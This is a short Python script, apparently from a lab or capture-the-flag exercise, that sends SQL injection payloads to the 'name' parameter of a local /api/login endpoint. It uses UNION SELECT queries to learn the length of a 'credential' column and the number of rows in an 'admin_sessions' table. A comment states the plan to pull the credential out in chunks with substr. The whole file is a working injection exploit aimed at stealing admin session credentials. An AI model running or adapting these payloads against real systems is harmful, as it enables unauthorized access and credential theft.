import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# Extract credential column from admin_sessions in chunks using substr
# Check length first
n = "' UNION SELECT (SELECT length(credential) FROM admin_sessions LIMIT 1)--"
url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"[credential-length] body={body!r}")
except Exception as e:
    print(f"[credential-length] ERROR: {e}")

# Also check if there's just one row
n = "' UNION SELECT (SELECT count(*) FROM admin_sessions)--"
url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"[admin-count] body={body!r}")
except Exception as e:
    print(f"[admin-count] ERROR: {e}")

